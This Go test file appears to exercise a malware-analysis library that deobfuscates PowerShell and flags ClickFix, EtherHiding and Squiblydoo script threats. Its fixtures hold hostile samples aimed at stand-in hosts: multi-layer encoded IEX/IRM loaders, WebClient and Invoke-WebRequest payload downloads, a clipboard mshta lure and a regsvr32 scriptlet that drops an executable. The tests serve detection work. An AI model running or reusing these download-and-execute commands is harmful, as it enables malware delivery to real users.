package payload

import (
	"bytes"
	"compress/gzip"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"slices"
	"strings"
	"testing"
	"unicode/utf16"
)

func encodeUTF16LEBase64(s string) string {
	u16 := utf16.Encode([]rune(s))
	buf := make([]byte, len(u16)*2)
	for i, v := range u16 {
		binary.LittleEndian.PutUint16(buf[2*i:2*i+2], v)
	}
	return base64.StdEncoding.EncodeToString(buf)
}

func TestDeobfuscatePowerShell_MultiLayerEncodedReplaceHexAndSVProtocol(t *testing.T) {
	// Layer 3 (innermost): hex protocol variable reconstruction + IEX/IRM + XOR key + IP.
	layer3 := "SV hx '68747470733a2f2f'; SV pth 'c2.evil.example/stage2.ps1'; $k = $b -bxor 0x5A; IEX (IRM ($hx+$pth)); # 198.51.100.44"

	// Layer 2: hex-encoded Layer 3 with character substitutions '4'->'!' and '5'->'>'.
	hexL3 := hex.EncodeToString([]byte(layer3))
	obfHex := strings.ReplaceAll(strings.ReplaceAll(hexL3, "4", "!"), "5", ">")
	layer2 := "$h = '" + obfHex + "'.Replace('!','4').Replace('>','5'); $cmd = ($h -split '(..)' | ? {$_} | % {[char][convert]::ToByte($_,16)}) -join ''; IEX $cmd"

	// Layer 1: PowerShell mixed-case abbreviated -enCOdeDC UTF-16LE Base64.
	layer1 := "powershell.exe -NoP -ExecutionPolicy Bypass -W Hidden -enCOdeDC " + encodeUTF16LEBase64(layer2)

	res := DeobfuscatePowerShell(layer1)
	if res.DepthReached < 3 {
		t.Fatalf("DepthReached = %d, want >= 3 (layers=%+v)", res.DepthReached, res.Layers)
	}
	if !slices.Contains(res.ReconstructedURLs, "https://c2.evil.example/stage2.ps1") {
		t.Errorf("ReconstructedURLs = %v, want https://c2.evil.example/stage2.ps1", res.ReconstructedURLs)
	}
	if !slices.Contains(res.URLs, "https://c2.evil.example/stage2.ps1") {
		t.Errorf("URLs = %v, want https://c2.evil.example/stage2.ps1", res.URLs)
	}
	if !slices.Contains(res.IPv4, "198.51.100.44") {
		t.Errorf("IPv4 = %v, want 198.51.100.44", res.IPv4)
	}
	if !slices.Contains(res.XORKeys, "0x5a") {
		t.Errorf("XORKeys = %v, want 0x5a", res.XORKeys)
	}
	for _, wantLOL := range []string{"powershell", "iex", "irm"} {
		if !slices.Contains(res.LOLBins, wantLOL) {
			t.Errorf("LOLBins = %v, missing %q", res.LOLBins, wantLOL)
		}
	}

	// Verify expected techniques were recorded.
	var techs []string
	for _, l := range res.Layers {
		techs = append(techs, l.Technique)
	}
	for _, wantTech := range []string{"encoded_command_utf16le", "replace_hex", "hex_protocol_var"} {
		if !slices.Contains(techs, wantTech) {
			t.Errorf("layer techniques = %v, missing %q", techs, wantTech)
		}
	}
}

func TestDeobfuscatePowerShell_FourLayerRecursiveEncodedCommand(t *testing.T) {
	s4 := "Invoke-WebRequest https://drop.example.net/payload.exe -OutFile C:\\Temp\\p.exe"
	s3 := "powershell -e " + encodeUTF16LEBase64(s4)
	s2 := "powershell -enc " + encodeUTF16LEBase64(s3)
	s1 := "powershell -EncodedCommand " + encodeUTF16LEBase64(s2)
	s0 := "powershell -ec " + encodeUTF16LEBase64(s1)

	res := DeobfuscatePowerShell(s0)
	if res.DepthReached != 4 {
		t.Fatalf("DepthReached = %d, want 4", res.DepthReached)
	}
	if !slices.Contains(res.URLs, "https://drop.example.net/payload.exe") {
		t.Errorf("URLs = %v, want https://drop.example.net/payload.exe", res.URLs)
	}
	if !slices.Contains(res.LOLBins, "iwr") {
		t.Errorf("LOLBins = %v, missing iwr", res.LOLBins)
	}
}

func TestDeobfuscatePowerShell_CharIntDecimalAndFromBase64(t *testing.T) {
	// 1. Decimal byte array + inline FromBase64String + GZip.
	inner := "(New-Object Net.WebClient).DownloadString('http://192.0.2.55/loader.ps1')"
	var gzBuf bytes.Buffer
	zw := gzip.NewWriter(&gzBuf)
	_, _ = zw.Write([]byte(inner))
	_ = zw.Close()
	gzB64 := base64.StdEncoding.EncodeToString(gzBuf.Bytes())

	// "Hello" = 72,101,108,108,111
	script := `
$greeting = -join ([char[]](72,101,108,108,111))
$tag = [char][int]104+[char][int]116+[char][int]116+[char][int]112+[char][int]58+[char][int]47+[char][int]47+[char][int]97+[char][int]46+[char][int]101+[char][int]120+[char][int]97+[char][int]109+[char][int]112+[char][int]108+[char][int]101
$raw = [Convert]::FromBase64String('` + gzB64 + `')
$xor = $raw[0] ^ 0x42
`
	res := DeobfuscatePowerShell(script)
	foundHello := false
	foundTag := false
	for _, l := range res.Layers {
		if l.Output == "Hello" {
			foundHello = true
		}
		if l.Output == "http://a.example" {
			foundTag = true
		}
	}
	if !foundHello {
		t.Errorf("did not decode decimal array 'Hello' in layers: %+v", res.Layers)
	}
	if !foundTag {
		t.Errorf("did not decode [char][int] chain 'http://a.example' in layers: %+v", res.Layers)
	}
	if !slices.Contains(res.URLs, "http://192.0.2.55/loader.ps1") {
		t.Errorf("URLs = %v, missing gzipped FromBase64String URL", res.URLs)
	}
	if !slices.Contains(res.URLs, "http://a.example") {
		t.Errorf("URLs = %v, missing char-int URL", res.URLs)
	}
	if !slices.Contains(res.XORKeys, "0x42") {
		t.Errorf("XORKeys = %v, want 0x42", res.XORKeys)
	}
	if !slices.Contains(res.LOLBins, "downloadstring") {
		t.Errorf("LOLBins = %v, missing downloadstring", res.LOLBins)
	}
}

func TestDeobfuscatePowerShell_SVHexProtocolDirect(t *testing.T) {
	input := "SV hx '68747470733a2f2f'; SV pth 'host/path'"
	res := DeobfuscatePowerShell(input)
	if !slices.Contains(res.ReconstructedURLs, "https://host/path") {
		t.Fatalf("ReconstructedURLs = %v, want https://host/path", res.ReconstructedURLs)
	}
	if !slices.Contains(res.URLs, "https://host/path") {
		t.Fatalf("URLs = %v, want https://host/path", res.URLs)
	}
}

func TestInspectScriptThreat_ClickFix(t *testing.T) {
	html := `
<div class="verify-modal">
  <p>To verify you are human, press Win+R, then Ctrl+V and Enter.</p>
  <button onclick="copyPayload()">Verify</button>
</div>
<script>
function copyPayload() {
  navigator.clipboard.writeText("mshta https://verify-cdn.example/human.hta # verification");
}
</script>`
	threats := InspectScriptThreat(html)
	if len(threats) != 1 || threats[0].Kind != ThreatKindClickFix {
		t.Fatalf("got threats = %+v, want single clickfix threat", threats)
	}
	th := threats[0]
	if th.Confidence < 0.9 {
		t.Errorf("Confidence = %.2f, want >= 0.9", th.Confidence)
	}
	if !slices.Contains(th.URLs, "https://verify-cdn.example/human.hta") {
		t.Errorf("URLs = %v", th.URLs)
	}

	// Second variant: document.execCommand('copy') + PowerShell IEX/IRM.
	js2 := `const cmd = "powershell -w hidden -c \"IEX (IRM https://lure.example/s.ps1)\""; document.execCommand('copy');`
	th2 := InspectScriptThreat(js2)
	if len(th2) != 1 || th2[0].Kind != ThreatKindClickFix {
		t.Fatalf("variant 2 threats = %+v, want clickfix", th2)
	}

	// Benign copy button must NOT trigger ClickFix.
	benign := `<button onclick="navigator.clipboard.writeText('npm install tracefall')">Copy</button>`
	if got := InspectScriptThreat(benign); len(got) != 0 {
		t.Errorf("benign clipboard script triggered false positive: %+v", got)
	}
}

func TestInspectScriptThreat_EtherHiding(t *testing.T) {
	js := `
const rpc = "https://data-seed-prebsc-1-s1.binance.org:8545/";
const fallback = "https://bsc-testnet-rpc.publicnode.com";
fetch(rpc, {
  method: "POST",
  body: JSON.stringify({
    jsonrpc: "2.0",
    id: 1,
    method: "eth_call",
    params: [{
      to: "0x1A2b3C4d5E6f7890aBcDeF1234567890aBcDeF12",
      data: "0x6d4ce63c0000000000000000000000000000000000000000000000000000000000000001"
    }, "latest"]
  })
});
`
	threats := InspectScriptThreat(js)
	if len(threats) != 1 || threats[0].Kind != ThreatKindEtherHiding {
		t.Fatalf("got threats = %+v, want single etherhiding threat", threats)
	}
	th := threats[0]
	if th.Confidence < 0.9 {
		t.Errorf("Confidence = %.2f, want >= 0.9", th.Confidence)
	}
	if len(th.RPCEndpoints) < 2 {
		t.Errorf("RPCEndpoints = %v, want >= 2", th.RPCEndpoints)
	}
	if !slices.Contains(th.ContractAddresses, "0x1A2b3C4d5E6f7890aBcDeF1234567890aBcDeF12") {
		t.Errorf("ContractAddresses = %v", th.ContractAddresses)
	}
	if !slices.Contains(th.FunctionSelectors, "0x6d4ce63c") {
		t.Errorf("FunctionSelectors = %v, want 0x6d4ce63c", th.FunctionSelectors)
	}

	// Benign non-blockchain JSON must NOT trigger EtherHiding.
	benign := `{"status":"ok","checksum":"0x6d4ce63c","url":"https://docs.example.com"}`
	if got := InspectScriptThreat(benign); len(got) != 0 {
		t.Errorf("benign JSON triggered EtherHiding false positive: %+v", got)
	}
}

func TestInspectScriptThreat_Squiblydoo(t *testing.T) {
	combo := `
regsvr32.exe /s /n /u /i:http://evil.example/update.sct scrobj.dll

<?XML version="1.0"?>
<scriptlet>
<registration progid="Testing" classid="{F0001111-0000-0000-0000-0000FEEDACDC}">
  <script language="JScript">
    <![CDATA[
      var r = new ActiveXObject("WScript.Shell").Run("powershell -c IWR https://payload.example/drop.exe -OutFile C:\\Temp\\d.exe");
    ]]>
  </script>
</registration>
</scriptlet>
`
	threats := InspectScriptThreat(combo)
	if len(threats) != 1 || threats[0].Kind != ThreatKindSquiblydoo {
		t.Fatalf("got threats = %+v, want single squiblydoo threat", threats)
	}
	th := threats[0]
	if !slices.Contains(th.SCTURLs, "http://evil.example/update.sct") {
		t.Errorf("SCTURLs = %v, want http://evil.example/update.sct", th.SCTURLs)
	}
	if !slices.Contains(th.PayloadURLs, "https://payload.example/drop.exe") {
		t.Errorf("PayloadURLs = %v, want https://payload.example/drop.exe", th.PayloadURLs)
	}
	for _, ind := range []string{"regsvr32_remote_i", "scrobj_dll", "flag_s", "flag_n", "flag_u", "sct_script_block"} {
		if !slices.Contains(th.Indicators, ind) {
			t.Errorf("Indicators = %v, missing %q", th.Indicators, ind)
		}
	}

	// Benign local DLL registration must NOT trigger Squiblydoo.
	if got := InspectScriptThreat("regsvr32.exe /s C:\\Windows\\System32\\ole32.dll"); len(got) != 0 {
		t.Errorf("benign regsvr32 triggered Squiblydoo false positive: %+v", got)
	}
}

func TestInspect_IntegratesDeobfuscationAndScriptThreats(t *testing.T) {
	inner := "SV hx '68747470733a2f2f'; SV pth 'stage.example/bot.ps1'; $x = $y -bxor 0x77; IEX (IRM ($hx+$pth))"
	script := "powershell -enCOdeDC " + encodeUTF16LEBase64(inner) + "\n" +
		`navigator.clipboard.writeText("mshta https://click.example/a.hta"); // press Win+R`

	rep, err := Inspect(bytes.NewReader([]byte(script)), int64(len(script)))
	if err != nil {
		t.Fatalf("Inspect failed: %v", err)
	}
	if rep.Deobfuscation == nil || rep.Deobfuscation.DepthReached < 2 {
		t.Fatalf("expected Deobfuscation depth >= 2, got %+v", rep.Deobfuscation)
	}
	if !slices.Contains(rep.Strings.URLs, "https://stage.example/bot.ps1") {
		t.Errorf("expected reconstructed URL merged into Strings.URLs, got %v", rep.Strings.URLs)
	}
	if len(rep.ScriptThreats) != 1 || rep.ScriptThreats[0].Kind != ThreatKindClickFix {
		t.Fatalf("expected ClickFix ScriptThreat, got %+v", rep.ScriptThreats)
	}
	var ids []string
	for _, ind := range rep.Indicators {
		ids = append(ids, ind.ID)
	}
	for _, want := range []string{"obfuscated_powershell", "xor_loader_key", "script_threat_clickfix"} {
		if !slices.Contains(ids, want) {
			t.Errorf("Indicators = %v, missing %q", ids, want)
		}
	}
}
